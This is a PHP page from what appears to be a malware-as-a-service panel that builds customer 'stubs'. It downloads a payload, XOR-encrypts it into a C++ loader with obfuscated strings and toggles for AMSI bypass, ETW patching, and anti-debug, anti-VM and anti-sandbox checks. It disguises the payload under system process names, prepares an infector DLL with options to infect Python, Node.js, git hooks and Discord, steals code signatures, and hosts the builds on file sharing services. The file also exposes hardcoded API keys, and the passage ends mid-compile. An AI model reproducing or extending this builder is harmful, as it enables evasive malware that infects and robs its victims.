<?php
if ($_SESSION['role'] == "Reseller") {
    header("location: ./?page=reseller-licenses");
    die();
}

require_once __DIR__ . '/../r2_upload.php';

// Toggle to enable debug mode (uses debug_exe_loader.cpp)
$DEBUG_MODE = false;

$ownerid = $_SESSION['ownerid'];

function SaveToFile($content) {
    $filePath = '/usr/share/nginx/html/app/pages/logs.txt';
    // Just append without reading entire file (much more efficient)
    file_put_contents($filePath, date('Y-m-d H:i:s') . ' - ' . $content . "\n", FILE_APPEND | LOCK_EX);
}

function UploadToCatbox($filePath, $fileName) {
    SaveToFile("Uploading $fileName to Catbox...");

    // Debug: Check file exists and get size
    if (!file_exists($filePath)) {
        SaveToFile("ERROR: File does not exist at path: $filePath");
        return false;
    }

    $fileSize = filesize($filePath);
    SaveToFile("DEBUG: File path: $filePath, File size: $fileSize bytes");

    if ($fileSize === 0) {
        SaveToFile("ERROR: File is empty (0 bytes)");
        return false;
    }

    $maxRetries = 3;
    $retryCount = 0;
    while ($retryCount < $maxRetries) {
        if ($retryCount > 0) {
            SaveToFile("Retry attempt $retryCount for $fileName");
            sleep(2);
        }

        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, "https://catbox.moe/user/api.php");
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_TIMEOUT, 60);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
        curl_setopt($ch, CURLOPT_HTTP_VERSION, CURL_HTTP_VERSION_1_1);
        curl_setopt($ch, CURLOPT_USERAGENT, "MediaUploader/1.0");
        curl_setopt($ch, CURLOPT_IPRESOLVE, CURL_IPRESOLVE_V4);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);

        $cfile = new CURLFile($filePath, 'application/octet-stream', $fileName);
        $postData = array(
            'reqtype' => 'fileupload',
            'userhash' => '202068c7d9ba79c08ddaa14bc',
            'fileToUpload' => $cfile
        );
        curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);

        // Debug: Log post data size
        SaveToFile("DEBUG: CURLFile created, MIME type: application/octet-stream, Filename: $fileName");

        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $uploadSize = curl_getinfo($ch, CURLINFO_SIZE_UPLOAD);
        $curlError = curl_error($ch);
        curl_close($ch);

        SaveToFile("Catbox response debug - HTTP: $httpCode, Response length: " . strlen($response) . ", Response: " . substr($response, 0, 500) . ", cURL Error: $curlError, Upload size: $uploadSize bytes");

        if ($httpCode === 200 && !empty($response)) {
            $trimmedResponse = trim($response);
            SaveToFile("Trimmed response: '$trimmedResponse', Is URL: " . (filter_var($trimmedResponse, FILTER_VALIDATE_URL) ? 'yes' : 'no'));
            if (filter_var($trimmedResponse, FILTER_VALIDATE_URL)) {
                // Verify uploaded file content
                SaveToFile("Verifying uploaded file content from Catbox...");
                $verifyCh = curl_init();
                curl_setopt($verifyCh, CURLOPT_URL, $trimmedResponse);
                curl_setopt($verifyCh, CURLOPT_RETURNTRANSFER, true);
                curl_setopt($verifyCh, CURLOPT_TIMEOUT, 30);
                curl_setopt($verifyCh, CURLOPT_FOLLOWLOCATION, true);
                curl_setopt($verifyCh, CURLOPT_SSL_VERIFYPEER, false);
                curl_setopt($verifyCh, CURLOPT_SSL_VERIFYHOST, 0);
                $verifyContent = curl_exec($verifyCh);
                $verifySize = strlen($verifyContent);
                $verifyHttpCode = curl_getinfo($verifyCh, CURLINFO_HTTP_CODE);
                curl_close($verifyCh);

                SaveToFile("Catbox verification - HTTP: $verifyHttpCode, Downloaded size: $verifySize bytes, Expected size: $fileSize bytes");

                if ($verifyHttpCode === 200 && $verifySize > 0 && $verifySize >= ($fileSize * 0.9)) {
                    SaveToFile("Catbox upload verification passed - file content matches");
                    return $trimmedResponse;
                } else {
                    SaveToFile("Catbox upload verification failed - file is empty or too small, falling back to R2");
                    // Fall back to R2
                    $r2Url = UploadToR2($filePath, $fileName, 'application/octet-stream');
                    if ($r2Url && filter_var($r2Url, FILTER_VALIDATE_URL)) {
                        SaveToFile("R2 fallback successful: $r2Url");
                        return $r2Url;
                    }
                    SaveToFile("R2 fallback also failed");
                }
            }
        } else {
            // Catbox returned error code or empty response, fall back to R2 immediately
            SaveToFile("Catbox upload failed with HTTP $httpCode, falling back to R2");
            $r2Url = UploadToR2($filePath, $fileName, 'application/octet-stream');
            if ($r2Url && filter_var($r2Url, FILTER_VALIDATE_URL)) {
                SaveToFile("R2 fallback successful: $r2Url");
                return $r2Url;
            }
            SaveToFile("R2 fallback also failed");
        }
        $retryCount++;
    }
    return false;
}

function UploadToPastebin($content, $title = 'Build Link') {
    SaveToFile("Uploading to Pastebin...");
    $ch = curl_init();

    curl_setopt_array($ch, [
        CURLOPT_URL => 'https://pastebin.com/api/api_post.php',
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => [
            'api_dev_key' => '0qDkYLiwGDblWO39c7_ENwvBEtyneRNG',
            'api_option' => 'paste',
            'api_paste_code' => $content,
            'api_paste_name' => $title,
            'api_paste_private' => '1', // Unlisted
            'api_paste_expire_date' => 'N' // Never expire
        ],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => 0,
        CURLOPT_TIMEOUT => 30
    ]);

    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($httpCode === 200 && !empty($response) && strpos($response, 'https://pastebin.com/') === 0) {
        SaveToFile("Pastebin upload successful: $response");
        return trim($response);
    }

    SaveToFile("Pastebin upload failed. HTTP: $httpCode, Response: $response");
    return false;
}

function SignFileWithSigthief($targetFile, $signatureUrl) {
    if (empty($signatureUrl) || !filter_var($signatureUrl, FILTER_VALIDATE_URL)) {
        return false;
    }
    
    SaveToFile("Applying signature from: $signatureUrl");
    
    // Download signature to temp file using cURL
    $tempSigPath = $targetFile . '.sig';
    $ch = curl_init($signatureUrl);
    $fp = fopen($tempSigPath, 'wb');
    
    curl_setopt_array($ch, [
        CURLOPT_FILE => $fp,
        CURLOPT_HEADER => 0,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_TIMEOUT => 30,
        CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => 0
    ]);
    
    curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $curlError = curl_error($ch);
    curl_close($ch);
    fclose($fp);

    if ($httpCode !== 200 || filesize($tempSigPath) == 0) {
        SaveToFile("ERROR: Failed to download signature file. HTTP: $httpCode, Error: $curlError");
        if (!$DEBUG_MODE) @unlink($tempSigPath);
        return false;
    }
    
    // Run sigthief to apply signature
    // Command: python3 sigthief.py -s <sig_file> -t <target_file>
    // Sigthief by default creates <target>_signed
    
    $sigthiefPath = '/usr/share/nginx/html/app/pages/sigthief.py';
    $cmd = "python3 " . escapeshellarg($sigthiefPath) . " -s " . escapeshellarg($tempSigPath) . " -t " . escapeshellarg($targetFile) . " 2>&1";
    
    SaveToFile("Running signing command...");
    exec($cmd, $output, $returnVar);
    
    // Clean up temp signature
    if (!$DEBUG_MODE) @unlink($tempSigPath);
    
    $signedFile = $targetFile . "_signed";
    
    if (file_exists($signedFile)) {
        SaveToFile("File signed successfully. Replacing original...");
        // Replace original with signed version
        if (rename($signedFile, $targetFile)) {
            return true;
        } else {
            SaveToFile("ERROR: Failed to replace original file with signed version");
            return false;
        }
    } else {
        SaveToFile("ERROR: Signing failed. Output: " . implode("\n", $output));
        return false;
    }
}

if (isset($_GET['check_build_status'])) {
    // Clear any existing output buffers (HTML layout, headers, etc) to ensure pure JSON response
    while (ob_get_level()) {
        ob_end_clean();
    }
    
    header('Content-Type: application/json');
    
    // Look for a build from this user in the last 5 minutes
    $result = misc\mysql\query("SELECT file_url, created_at FROM `stub_builds` WHERE `owner_id` = ? AND `created_at` > (NOW() - INTERVAL 5 MINUTE) ORDER BY `id` DESC LIMIT 1", [$_SESSION['ownerid']]);
    
    if ($result->num_rows > 0) {
        $row = mysqli_fetch_assoc($result->result);
        
        // Generate the classic filename format: RANDOM-USERNAME.exe
        $randomPrefix = misc\etc\generateRandomString_UPPERCASE(7);
        $dynamicFilename = $randomPrefix . '-' . $_SESSION['username'] . '.exe';
        
        echo json_encode([
            'status' => 'found', 
            'url' => $row['file_url'],
            'filename' => $dynamicFilename,
            'timestamp' => $row['created_at']
        ]);
    } else {
        echo json_encode(['status' => 'pending']);
    }
    exit;
}

if (isset($_GET['download_proxy'])) {
    $url = $_GET['download_proxy'];

    // Validate URL - Accept both Catbox and R2 URLs
    if (filter_var($url, FILTER_VALIDATE_URL) && (strpos($url, 'catbox.moe') !== false || strpos($url, 'r2.cloudflarestorage.com') !== false || strpos($url, '.r2.dev') !== false)) {
        $filename = isset($_GET['filename']) ? basename($_GET['filename']) : 'stub.exe';

        // Remove any non-standard characters from filename for safety
        $filename = preg_replace('/[^a-zA-Z0-9._-]/', '', $filename);
        if (empty($filename)) $filename = 'stub.exe';

        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . $filename . '"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');

        // Clear buffer
        while (ob_get_level()) {
            ob_end_clean();
        }

        // Use cURL instead of readfile for better reliability with remote files
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, false); // Write directly to output
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
        curl_exec($ch);
        curl_close($ch);
        exit;
    }
}

if (isset($_POST['dlstub'])) {
        // Ensure script continues even if client disconnects (timeout)
        ignore_user_abort(true);
        set_time_limit(0);

        SaveToFile("=== Build Stub Request Received ===");
        SaveToFile("POST dlstub value: " . (isset($_POST['dlstub']) ? $_POST['dlstub'] : 'NOT SET'));
        SaveToFile("Session ID: " . session_id());
        SaveToFile("Session username: " . (isset($_SESSION['username']) ? $_SESSION['username'] : 'NOT SET'));
        SaveToFile("Session ownerid: " . (isset($_SESSION['ownerid']) ? $_SESSION['ownerid'] : 'NOT SET'));
        
        // Check if ownerid is set
        if (!isset($_SESSION['ownerid']) || empty($_SESSION['ownerid'])) {
            SaveToFile("ERROR: ownerid not set in session");
            dashboard\primary\error("Owner ID not found in session. Please log in again.");
            exit;
        }
        
        // Prevent duplicate processing
        $processingKey = 'dlstub_processing_' . session_id();
        if (isset($_SESSION[$processingKey])) {
            SaveToFile("Build stub already in progress, skipping duplicate request");
            dashboard\primary\error("Build stub already in progress");
            exit;
        }
        
        $_SESSION[$processingKey] = true;
        register_shutdown_function(function() use ($processingKey) {
            unset($_SESSION[$processingKey]);
        });
        
        
        // Use debug loader if debug mode is enabled
        if ($DEBUG_MODE) {
            $loaderFile = __DIR__ . '/debug_exe_loader.cpp';
            SaveToFile("DEBUG MODE: Using debug_exe_loader.cpp");
        } else {
            $loaderFile = __DIR__ . '/exe_loader.cpp';
        }
        
        SaveToFile("Checking for loader file at: $loaderFile");
        if (!file_exists($loaderFile)) {
            SaveToFile("ERROR: Loader file not found: " . basename($loaderFile));
            SaveToFile("Current directory: " . __DIR__);
            $dirContents = @scandir(__DIR__);
            SaveToFile("Directory contents: " . ($dirContents ? implode(', ', $dirContents) : 'Could not read directory'));
            dashboard\primary\error("Loader file not found: " . basename($loaderFile));
            exit;
        }
        
        SaveToFile("Loader file found: " . basename($loaderFile));

        // Fetch user configuration
        $configQuery = misc\mysql\query("SELECT * FROM stub_configs WHERE owner_id = ?", [$_SESSION['ownerid']]);
        $stubConfig = mysqli_fetch_assoc($configQuery->result) ?? [];

        $accQuery = misc\mysql\query("SELECT infect_cpp_sdk, infect_imgui_files, survive_windows_resets, infect_python_files, infect_nodejs_files, infect_powershell_files, infect_git_hooks, infect_lnk_files, infect_discord, signature_sigthief FROM accounts WHERE ownerid = ?", [$_SESSION['ownerid']]);
        $accConfig = mysqli_fetch_assoc($accQuery->result) ?? [];

        $config = array_merge($stubConfig, $accConfig);
        SaveToFile("Fetched user stub configuration: " . ($config ? "YES" : "NO"));
                
        // Production Pastebin URL: geckgT7f
        // Development Pastebin URL: txXQaGn9
        
        // Step 1: Fetch the exe URL from pastebin
        $pastebinUrl = 'https://pastebin.com/raw/geckgT7f'; // txXQaGn9
        
        $ch = curl_init($pastebinUrl);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_TIMEOUT => 30,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1
        ]);
        
        $response = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        
        if ($httpCode !== 200 || empty($response)) {
            SaveToFile("ERROR: Failed to fetch pastebin URL. HTTP: $httpCode");
            dashboard\primary\error("Failed to fetch pastebin URL. HTTP: $httpCode");
            exit;
        }
        
        $exeUrl = trim($response);
        if (empty($exeUrl) || !filter_var($exeUrl, FILTER_VALIDATE_URL)) {
            SaveToFile("ERROR: Invalid exe URL from pastebin: " . substr($exeUrl, 0, 200));
            dashboard\primary\error("Invalid exe URL from pastebin");
            exit;
        }
        

        $ch = curl_init($exeUrl);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_BINARYTRANSFER => true,
            CURLOPT_TIMEOUT => 300,
            CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,
            CURLOPT_SSL_VERIFYPEER => true,
            CURLOPT_SSL_VERIFYHOST => 2,
            CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        ]);
        
        $exeData = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $error = curl_error($ch);
        curl_close($ch);
        
        if ($httpCode !== 200 || empty($exeData)) {
            SaveToFile("Download failed. HTTP: $httpCode, Error: $error. Retrying with HTTP/1.0...");
            // Retry with HTTP/1.0
            $ch = curl_init($exeUrl);
            curl_setopt_array($ch, [
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_FOLLOWLOCATION => true,
                CURLOPT_BINARYTRANSFER => true,
                CURLOPT_TIMEOUT => 300,
                CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_0,
                CURLOPT_SSL_VERIFYPEER => false,
                CURLOPT_SSL_VERIFYHOST => 0,
                CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            ]);
            
            $exeData = curl_exec($ch);
            $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
            $error = curl_error($ch);
            curl_close($ch);
            
            if ($httpCode !== 200 || empty($exeData)) {
                SaveToFile("ERROR: Failed to download exe file after retry. HTTP: $httpCode, Error: $error");
                dashboard\primary\error("Failed to download exe file. HTTP: $httpCode, Error: $error");
                exit;
            }
            SaveToFile("Download succeeded on retry. Size: " . strlen($exeData) . " bytes");
        } else {
            SaveToFile("Step 2: Successfully downloaded exe file. Size: " . strlen($exeData) . " bytes");
        }

        // Generate Build ID
        $buildId = sha1(misc\etc\generateRandomString_UPPERCASE(32));
        $buildId = substr($buildId, 0, 6) . substr($buildId, -6);
        SaveToFile("Generated Build ID: " . $buildId);
        SaveToFile("Step 3: Encrypting exe data and generating vector...");
        
        // Generate random decryption key (24 characters)
        $decryptionKey = sha1(misc\etc\generateRandomString_UPPERCASE(18));
        SaveToFile("Generated decryption key: " . $decryptionKey);
        
        // Encrypt exe data using XOR cipher
        $exeSize = strlen($exeData);
        $encryptedData = '';
        $keyLength = strlen($decryptionKey);
        for ($i = 0; $i < $exeSize; $i++) {
            $encryptedData .= chr(ord($exeData[$i]) ^ ord($decryptionKey[$i % $keyLength]));
        }
        
        SaveToFile("Step 3: Encrypted exe data. Original size: $exeSize bytes");
        
        // Generate raw byte array + vector built from that range. A plain
        // `const std::vector<uint8_t> x = {...}` makes gcc materialise a
        // multi-megabyte initializer_list copy on the STACK at startup, which
        // overflows the default 2 MB stack before main() runs (0xC00000FD).
        $bytes = unpack('C*', $encryptedData);
        $vectorCode = "static const unsigned char embedded_exe_raw[] = {\n";
        $lineCount = 0;
        foreach ($bytes as $byte) {
            if ($lineCount % 16 == 0) {
                $vectorCode .= "    ";
            }
            $vectorCode .= sprintf("0x%02X", $byte);
            if ($lineCount < count($bytes) - 1) {
                $vectorCode .= ",";
            }
            $lineCount++;
            if ($lineCount % 16 == 0) {
                $vectorCode .= "\n";
            } else {
                $vectorCode .= " ";
            }
        }
        if ($lineCount % 16 != 0) {
            $vectorCode .= "\n";
        }
        $vectorCode .= "};\n";
        $vectorCode .= "const std::vector<uint8_t> embedded_exe_data(embedded_exe_raw, embedded_exe_raw + sizeof(embedded_exe_raw));\n";
        
        SaveToFile("Step 3: Generated encrypted vector code. Size: " . strlen($vectorCode) . " bytes");
                
        // Step 3.5: Handle Icon and Resources
        $resourceObj = "";
        $rcFilePath = "";
        $iconFilePath = "";
        
        if ($config && (!empty($config['icon_url']) || !empty($config['file_description']))) {
            SaveToFile("Step 3.5: Generating resource file...");
            $rcContent = "";
            
            if (!empty($config['icon_url'])) {
                // Use cURL instead of file_get_contents for robust download with headers
                $ch = curl_init($config['icon_url']);
                curl_setopt_array($ch, [
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_FOLLOWLOCATION => true,
                    CURLOPT_TIMEOUT => 30,
                    CURLOPT_USERAGENT => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                    CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                    CURLOPT_SSL_VERIFYPEER => false,
                    CURLOPT_SSL_VERIFYHOST => 0
                ]);
                $iconData = curl_exec($ch);
                $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
                $curlError = curl_error($ch);
                curl_close($ch);
                
                if ($httpCode === 200 && $iconData) {
                    SaveToFile("Icon downloaded successfully. Size: " . strlen($iconData) . " bytes");
                    $iconFilePath = __DIR__ . '/' . $randomString . '.ico';
                    
                    // Detect if icon is not .ico format and convert
                    $iconUrl = $config['icon_url'];
                    $isIco = (stripos($iconUrl, '.ico') !== false);
                    
                    if (!$isIco) {
                        // Save temp file with original extension
                        $tempIconPath = __DIR__ . '/' . $randomString . '_temp_icon';
                        file_put_contents($tempIconPath, $iconData);
                        
                        // Convert to .ico using ImageMagick
                        $convertCmd = "convert " . escapeshellarg($tempIconPath) . " -resize 256x256 " . escapeshellarg($iconFilePath) . " 2>&1";
                        $convertOutput = shell_exec($convertCmd);
                        
                        // Clean up temp file
                        if (!$DEBUG_MODE) @unlink($tempIconPath);
                        
                        if (file_exists($iconFilePath)) {
                            SaveToFile("Icon auto-converted to .ico format");
                        } else {
                            SaveToFile("Icon conversion failed: " . $convertOutput);
                            // Fallback: save original
                            file_put_contents($iconFilePath, $iconData);
                        }
                    } else {
                        // Already .ico, save directly
                        file_put_contents($iconFilePath, $iconData);
                    }
                    
                    $rcContent .= "MAINICON ICON \"" . addslashes($iconFilePath) . "\"\n";
                    SaveToFile("Icon downloaded and added to RC");
                }
            }
            
            if (!empty($config['file_description']) || !empty($config['product_name'])) {
                $rcContent .= "1 VERSIONINFO\n";
                $rcContent .= "FILEVERSION 1,0,0,0\n";
                $rcContent .= "PRODUCTVERSION 1,0,0,0\n";
                $rcContent .= "BEGIN\n";
                $rcContent .= "    BLOCK \"StringFileInfo\"\n";
                $rcContent .= "    BEGIN\n";
                $rcContent .= "        BLOCK \"040904E4\"\n";
                $rcContent .= "        BEGIN\n";
                if ($config['company_name']) $rcContent .= "            VALUE \"CompanyName\", \"" . addslashes($config['company_name']) . "\"\n";
                if ($config['file_description']) $rcContent .= "            VALUE \"FileDescription\", \"" . addslashes($config['file_description']) . "\"\n";
                if ($config['product_name']) $rcContent .= "            VALUE \"ProductName\", \"" . addslashes($config['product_name']) . "\"\n";
                if ($config['copyright']) $rcContent .= "            VALUE \"LegalCopyright\", \"" . addslashes($config['copyright']) . "\"\n";
                if ($config['trademark']) $rcContent .= "            VALUE \"LegalTrademarks\", \"" . addslashes($config['trademark']) . "\"\n";
                if ($config['original_filename']) $rcContent .= "            VALUE \"OriginalFilename\", \"" . addslashes($config['original_filename']) . "\"\n";
                $rcContent .= "            VALUE \"FileVersion\", \"1.0.0.0\"\n";
                $rcContent .= "            VALUE \"ProductVersion\", \"1.0.0.0\"\n";
                $rcContent .= "        END\n";
                $rcContent .= "    END\n";
                $rcContent .= "    BLOCK \"VarFileInfo\"\n";
                $rcContent .= "    BEGIN\n";
                $rcContent .= "        VALUE \"Translation\", 0x409, 1252\n";
                $rcContent .= "    END\n";
                $rcContent .= "END\n";
            }
            
            if ($rcContent) {
                $rcFilePath = __DIR__ . '/' . $randomString . '.rc';
                file_put_contents($rcFilePath, $rcContent);
                $resourceObj = __DIR__ . '/' . $randomString . '_res.o';
                
                $windres = trim(shell_exec("which x86_64-w64-mingw32-windres 2>/dev/null"));
                if ($windres) {
                    $rcCmd = "$windres " . escapeshellarg($rcFilePath) . " -O coff -o " . escapeshellarg($resourceObj);
                    exec($rcCmd, $rcOut, $rcRet);
                    if ($rcRet === 0) {
                        SaveToFile("Resource compilation successful");
                    } else {
                        SaveToFile("Resource compilation failed: " . implode("\n", $rcOut));
                        $resourceObj = "";
                    }
                }
            }
        }

        // Step 4: Read loader source and replace placeholders
        $originalContents = file_get_contents($loaderFile);
        if ($originalContents === false) {
            SaveToFile("ERROR: Failed to read the loader file");
            dashboard\primary\error("Failed to read the loader file.");
            exit;
        }
        SaveToFile("Loader source: " . basename($loaderFile) . " size=" . strlen($originalContents) . " md5=" . md5($originalContents));
        
        // Replace decryption key placeholder
        $modifiedContents = str_replace('DECRYPTION_KEY_PLACEHOLDER', $decryptionKey, $originalContents);
        // Replace embedded exe data placeholder
        $modifiedContents = str_replace('// EMBEDDED_EXE_DATA_PLACEHOLDER', $vectorCode, $modifiedContents);
        
        // Seed key: 32 raw bytes, fixed on both sides (kSeedBytes in the .cpp).
        // Every string literal in the loader is encrypted with THIS, so the
        // binary carries no readable text; the per-build key is itself one of
        // those encrypted strings and is only recovered at runtime.
        $seedKey = hex2bin('F78ADA33E52A6DE1FE9CB9117F56415173DB2200034832C3CD3350F7EE84E03A');

        function encryptString($plain, $key) {
            $encrypted = '';
            $keyLength = strlen($key);
            for ($i = 0; $i < strlen($plain); $i++) {
                // XOR with key, then add 1 to avoid null bytes (0x00 becomes 0x01)
                $xored = ord($plain[$i]) ^ ord($key[$i % $keyLength]);
                $encrypted .= chr(($xored + 1) & 0xFF);
            }
            // Convert to hex escape sequence format
            $hexString = '';
            for ($i = 0; $i < strlen($encrypted); $i++) {
                $hexString .= '\x' . sprintf('%02X', ord($encrypted[$i]));
            }
            return $hexString;
        }

        // two-stage escape, same as the source literal the .cpp expects
        function encryptForSource($plain, $key) {
            $encrypted = encryptString($plain, $key);
            $escaped = '';
            for ($i = 0; $i < strlen($encrypted); $i++) {
                $escaped .= '\x' . sprintf('%02X', ord($encrypted[$i]));
            }
            return $escaped;
        }

        // Strings to encrypt - every literal that must not survive in the binary
        $stringsToEncrypt = [
            'ENCRYPTED_REGISTRY_KEY_PATH' => 'Software\Classes\CLSID\{B2A99B9A-0A6C-4B6A-B5D2-99933B4D5E6F}',
            'ENCRYPTED_REGISTRY_VALUE_AUTHENTICATION' => 'Version',
            'ENCRYPTED_REGISTRY_VALUE_BUILD_ID' => 'Instance',
            'ENCRYPTED_NTDLL_DLL' => 'ntdll.dll',
            'ENCRYPTED_AMSI_DLL' => 'amsi.dll',
            'ENCRYPTED_ETW_EVENT_WRITE' => 'EtwEventWrite',
            'ENCRYPTED_AMSI_SCAN_BUFFER' => 'AmsiScanBuffer',
            'ENCRYPTED_AUTHENTICATION' => $_SESSION['ownerid'],
            'ENCRYPTED_BUILD_ID' => $buildId,
            'ENCRYPTED_DECRYPTION_KEY' => $decryptionKey,
            'ENCRYPTED_EXPLORER_EXE' => 'explorer.exe',
            'ENCRYPTED_DRIVE_C' => 'C:\\',
            'ENCRYPTED_BACKSLASH' => '\\',
            'ENCRYPTED_QUOTE' => '"',
            'ENCRYPTED_DOT' => '.',
            'ENCRYPTED_UNDERSCORE' => '_',
            'ENCRYPTED_EXT_EXE' => '.exe',
            'ENCRYPTED_LETTER_A' => 'a',
            'ENCRYPTED_NAME_1' => 'svchost.exe',
            'ENCRYPTED_NAME_2' => 'conhost.exe',
            'ENCRYPTED_NAME_3' => 'RuntimeBroker.exe',
            'ENCRYPTED_NAME_4' => 'SearchApp.exe',
            'ENCRYPTED_NAME_5' => 'ShellExperienceHost.exe',
            'ENCRYPTED_NAME_6' => 'dllhost.exe'
        ];

        foreach ($stringsToEncrypt as $placeholder => $plainString) {
            $escaped = encryptForSource($plainString, $seedKey);
            $modifiedContents = str_replace('"' . $placeholder . '"', '"' . $escaped . '"', $modifiedContents);
        }

        SaveToFile("Step 4: Encrypted strings replaced with build-time encryption");

        // Protection toggles
        $antiDebug = ($config && $config['anti_debug']) ? "true" : "false";
        $antiVM = ($config && $config['anti_vm']) ? "true" : "false";
        $antiSandbox = ($config && $config['anti_sandbox']) ? "true" : "false";

        $modifiedContents = str_replace('// ANTI_DEBUG_TOGGLE', "const bool enable_anti_debug = $antiDebug;", $modifiedContents);
        $modifiedContents = str_replace('// ANTI_VM_TOGGLE', "const bool enable_anti_vm = $antiVM;", $modifiedContents);
        $modifiedContents = str_replace('// ANTI_SANDBOX_TOGGLE', "const bool enable_anti_sandbox = $antiSandbox;", $modifiedContents);

        // New toggles
        $bypassAmsi = ($config && $config['bypass_amsi']) ? "true" : "false";
        $patchEtw = ($config && $config['patch_etw']) ? "true" : "false";

        $modifiedContents = str_replace('// BYPASS_AMSI_TOGGLE', "const bool enable_bypass_amsi = $bypassAmsi;", $modifiedContents);
        $modifiedContents = str_replace('// PATCH_ETW_TOGGLE', "const bool enable_patch_etw = $patchEtw;", $modifiedContents);
        
        SaveToFile("Step 4: Authentication, decryption key, and embedded data replaced");
        
        $randomString = misc\etc\generateRandomString_UPPERCASE(7);
        $newFileName = $randomString . '-' . $_SESSION['username'] . '.cpp';
        $newFilePath = __DIR__ . '/' . $newFileName;
        
        if (file_put_contents($newFilePath, $modifiedContents) === false) {
            SaveToFile("ERROR: Failed to write to the new file");
            dashboard\primary\error("Failed to write to the new file.");
            exit;
        }
        
        // Step 4.5: Handle Infector DLL
        SaveToFile("Step 4.5: Preparing Infector DLL...");
        $dllInfectorFile = __DIR__ . '/dll_infector.cpp';
        if (file_exists($dllInfectorFile)) {
            $dllContents = file_get_contents($dllInfectorFile);
            $dllContents = str_replace('BUILD_ID_DLL_PLACEHOLDER', $buildId, $dllContents);
            
            $dllSourceFile = __DIR__ . '/' . $randomString . '-infector.cpp';
            file_put_contents($dllSourceFile, $dllContents);
            SaveToFile("Infector DLL source prepared");
        } else {
            SaveToFile("ERROR: Infector DLL source not found at $dllInfectorFile");
        }
        
    
        $outputDir = '/usr/share/nginx/html/app/pages/UdLoggerBuilds';
        if (!is_dir($outputDir)) {
            mkdir($outputDir, 0775, true);
        }
        
        $outputExeName = str_replace('.cpp', '.exe', $newFileName);
        $outputFile = $outputDir . '/' . $outputExeName;
        $outputFileEscaped = escapeshellarg($outputFile);
        $inputFile = escapeshellarg($newFilePath);
        
        // Find MinGW compiler
        $mingwCompilers = [
            'x86_64-w64-mingw32-g++-posix',
            'i686-w64-mingw32-g++-posix',
            'x86_64-w64-mingw32-g++',
            'i686-w64-mingw32-g++',
            'mingw32-g++'
        ];
        
        $compiler = '';
        foreach ($mingwCompilers as $comp) {
            $compilerPath = trim(shell_exec("which $comp 2>/dev/null"));
            if (!empty($compilerPath) && file_exists($compilerPath)) {
                $compiler = $compilerPath;
                break;
            }
        }
        
        if (empty($compiler)) {
            SaveToFile("ERROR: MinGW-w64 compiler not found");
            dashboard\primary\error("MinGW-w64 compiler not found. Install with: apt-get install g++-mingw-w64-x86-64");
            exit;
        }
        
        $mingwSysroot = '/usr/x86_64-w64-mingw32';
        $mingwInclude = $mingwSysroot . '/include';
        $mingwLib = $mingwSysroot . '/lib';
        
        $resourceFileEscaped = $resourceObj ? escapeshellarg($resourceObj) : "";
        // MinGW ignores #pragma comment(linker, "/SUBSYSTEM:..."), so the subsystem
        // must come from the driver: debug builds get a real console, release stays silent.
        $subsystemFlag = $DEBUG_MODE ? '-mconsole' : '-mwindows';
        SaveToFile("Subsystem flag: $subsystemFlag");
        $command = "$compiler -std=c++17 -O2 -s -static $subsystemFlag -Wl,--stack,16777216 -DUNICODE -D_UNICODE -I" . escapeshellarg($mingwInclude) . " -L" . escapeshellarg($mingwLib) . " -o $outputFileEscaped $inputFile $resourceFileEscaped 2>&1";
        
        exec($command, $output, $returnVar);
        
        $outputStr = implode("\n", $output);
        
        if ($returnVar !== 0) {
            SaveToFile("ERROR: Loader compilation failed. Output: $outputStr");
            if (!$DEBUG_MODE) {
                if (isset($dllSourceFile) && file_exists($dllSourceFile)) {
                    @unlink($dllSourceFile);
                }
                if (isset($newFilePath) && file_exists($newFilePath)) {
                    @unlink($newFilePath);
                }
            }
            dashboard\primary\error("Loader compilation failed. Output: " . addslashes($outputStr));
            exit;
        }
        
